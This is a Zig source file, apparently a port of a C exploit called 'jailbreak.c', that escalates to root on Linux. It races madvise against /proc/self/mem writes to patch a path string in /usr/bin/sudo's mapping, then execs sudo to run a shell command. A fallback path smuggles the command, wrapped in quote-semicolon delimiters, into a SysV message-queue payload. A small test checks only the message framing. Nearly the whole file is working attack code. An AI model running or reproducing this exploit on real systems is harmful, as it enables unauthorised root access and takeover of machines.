// Port of jailbreak.c. Verification must never execute this entry point.
const std = @import("std");

pub fn main(init: std.process.Init) !void {
    const args = try init.minimal.args.toSlice(init.arena.allocator());
    if (args.len != 2) {
        var usage: [1024]u8 = undefined;
        const line = try std.fmt.bufPrint(&usage, "usage: {s} [cmd]\n", .{args[0]});
        try std.Io.File.stdout().writeStreamingAll(init.io, line);
        return;
    }
    // Linux libc uses 84 for _SC_NPROCESSORS_ONLN. std.c._SC omits this constant.
    const processor_count = sysconf(84);
    if (processor_count < 1) return error.ProcessorCountFailed;
    if (processor_count == 1) {
        try sendCommand(args[1]);
        return;
    }
    try patchSudo();
    const arguments = [_:null]?[*:0]const u8{ "/bin/sh", "/bin/sh", "-c", args[1] };
    if (execv(sudo_path, &arguments) != -1) unreachable;
    return error.ExecFailed;
}

const sudo_path = "/usr/bin/sudo";
const replacement = "/tmp/su\x00";
const map_bytes = 4096;
const attempts_max = 10_000_000;
const message_bytes_max = 1024;
// Includes the C literal's terminating NUL, as in sizeof(MSG) in jailbreak.c.
const message_header = "\xff\xff\xff\x7f\x00\x00\x00\x00\x24\x01" ++
    "\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";

extern "c" fn sysconf(name: c_int) c_long;
extern "c" fn msgget(key: c_int, flags: c_int) c_int;
extern "c" fn msgsnd(queue: c_int, message: *const anyopaque, size: usize, flags: c_int) c_int;
extern "c" fn msgrcv(
    queue: c_int,
    message: *anyopaque,
    size: usize,
    message_type: c_long,
    flags: c_int,
) isize;
extern "c" fn execv(path: [*:0]const u8, argv: [*:null]const ?[*:0]const u8) c_int;

fn prepareMessage(buffer: *[message_bytes_max]u8, command: []const u8) !usize {
    // C passes msgsz including mtype. Keep that wire size, but zero its extra tail.
    const overhead = message_header.len + 5;
    const command_bytes_max = buffer.len - @sizeOf(c_long) - overhead;
    if (command.len > command_bytes_max) return error.CommandTooLong;
    @memset(buffer, 0);
    @memcpy(buffer[0..message_header.len], message_header);
    const text = try std.fmt.bufPrint(buffer[message_header.len..], "\";{s};\"", .{command});
    const size = message_header.len + text.len + 1;
    std.debug.assert(size + @sizeOf(c_long) <= buffer.len);
    return size;
}

fn sendCommand(command: []const u8) !void {
    var message: [message_bytes_max]u8 align(@alignOf(c_long)) = undefined;
    const size = try prepareMessage(&message, command);
    const queue = msgget(0xa1230f, 0);
    if (queue < 0) return error.MessageQueueOpenFailed;
    if (msgsnd(queue, &message, size, 0) != 0) return error.MessageSendFailed;
    // msgrcv needs room for mtype in addition to the requested 65536 payload bytes.
    var reply: [65536 + @sizeOf(c_long)]u8 align(@alignOf(c_long)) = undefined;
    if (msgrcv(queue, &reply, 65536, 0x7fffffff, 0) < 0) return error.MessageReceiveFailed;
}

const Advice = struct {
    mapping: *align(std.heap.page_size_min) anyopaque,
    stop: std.atomic.Value(bool) = .init(false),
    failed: std.atomic.Value(bool) = .init(false),
};

fn discardPages(argument: ?*anyopaque) callconv(.c) ?*anyopaque {
    const advice: *Advice = @ptrCast(@alignCast(argument.?));
    for (0..attempts_max) |_| {
        if (advice.stop.load(.acquire)) break;
        if (std.c.madvise(advice.mapping, map_bytes, std.c.MADV.DONTNEED) != 0) {
            advice.failed.store(true, .release);
            break;
        }
    }
    return null;
}

fn patchSudo() !void {
    const sudo = std.c.open(sudo_path, .{ .ACCMODE = .RDONLY });
    if (sudo < 0) return error.SudoOpenFailed;
    defer closeChecked(sudo);
    const size = std.c.lseek(sudo, 0, std.c.SEEK.END);
    if (size < 0) return error.SudoSeekFailed;
    if (size < map_bytes) return error.SudoTooSmall;
    const mapping = std.c.mmap(null, map_bytes, .{ .READ = true }, .{ .TYPE = .PRIVATE }, sudo, 0);
    if (mapping == std.c.MAP_FAILED) return error.MappingFailed;
    const aligned: *align(std.heap.page_size_min) anyopaque = @alignCast(mapping);
    defer {
        if (std.c.munmap(aligned, map_bytes) != 0) std.log.err("munmap failed", .{});
    }
    const bytes: [*]const u8 = @ptrCast(mapping);
    const offset = std.mem.find(u8, bytes[0..map_bytes], "/lib") orelse return;
    // pwrite copies all eight bytes, so the complete replacement must fit in the mapping.
    if (offset > map_bytes - replacement.len) return error.ReplacementOutOfBounds;
    const memory = std.c.open("/proc/self/mem", .{ .ACCMODE = .RDWR });
    if (memory < 0) return error.MemoryOpenFailed;
    defer closeChecked(memory);
    var advice: Advice = .{ .mapping = aligned };
    var thread: std.c.pthread_t = undefined;
    if (std.c.pthread_create(&thread, null, discardPages, &advice) != .SUCCESS) {
        return error.ThreadCreateFailed;
    }
    defer {
        advice.stop.store(true, .release);
        // Joining before unmapping is required even if a positioned write fails.
        if (std.c.pthread_join(thread, null) != .SUCCESS) @panic("pthread_join failed");
    }
    var prefix: [4]u8 = "/lib".*;
    const address: i64 = @intCast(@intFromPtr(bytes + offset));
    for (0..attempts_max) |attempt| {
        if (advice.failed.load(.acquire)) return error.AdviceFailed;
        if (!std.mem.eql(u8, &prefix, "/lib")) return;
        const written = std.c.pwrite(memory, replacement.ptr, replacement.len, address);
        if (written < 0) return error.MemoryWriteFailed;
        if (written != replacement.len) return error.ShortMemoryWrite;
        if (attempt & 0xff == 0) {
            const read = std.c.pread(sudo, &prefix, prefix.len, @intCast(offset));
            if (read < 0) return error.SudoReadFailed;
            if (read != prefix.len) return error.ShortSudoRead;
        }
    }
    if (advice.failed.load(.acquire)) return error.AdviceFailed;
}

fn closeChecked(file: std.c.fd_t) void {
    if (std.c.close(file) != 0) std.log.err("close failed", .{});
}

// Inspect only message bytes and bounds. Do not call SysV IPC or the jailbreak entry point.
test "message framing and command bounds" {
    var message: [message_bytes_max]u8 = undefined;
    const size = try prepareMessage(&message, "id");
    try std.testing.expectEqual(message_header.len + 7, size);
    try std.testing.expectEqualSlices(u8, message_header, message[0..message_header.len]);
    try std.testing.expectEqualStrings("\";id;\"", message[message_header.len .. size - 1]);
    for (message[size - 1 .. size + @sizeOf(c_long)]) |byte| {
        try std.testing.expectEqual(@as(u8, 0), byte);
    }
    const command_bytes_max = message_bytes_max - @sizeOf(c_long) - message_header.len - 5;
    const maximum: [command_bytes_max]u8 = @splat('x');
    try std.testing.expectEqual(
        message_bytes_max - @sizeOf(c_long),
        try prepareMessage(&message, &maximum),
    );
    const oversized: [command_bytes_max + 1]u8 = @splat('x');
    try std.testing.expectError(error.CommandTooLong, prepareMessage(&message, &oversized));
}
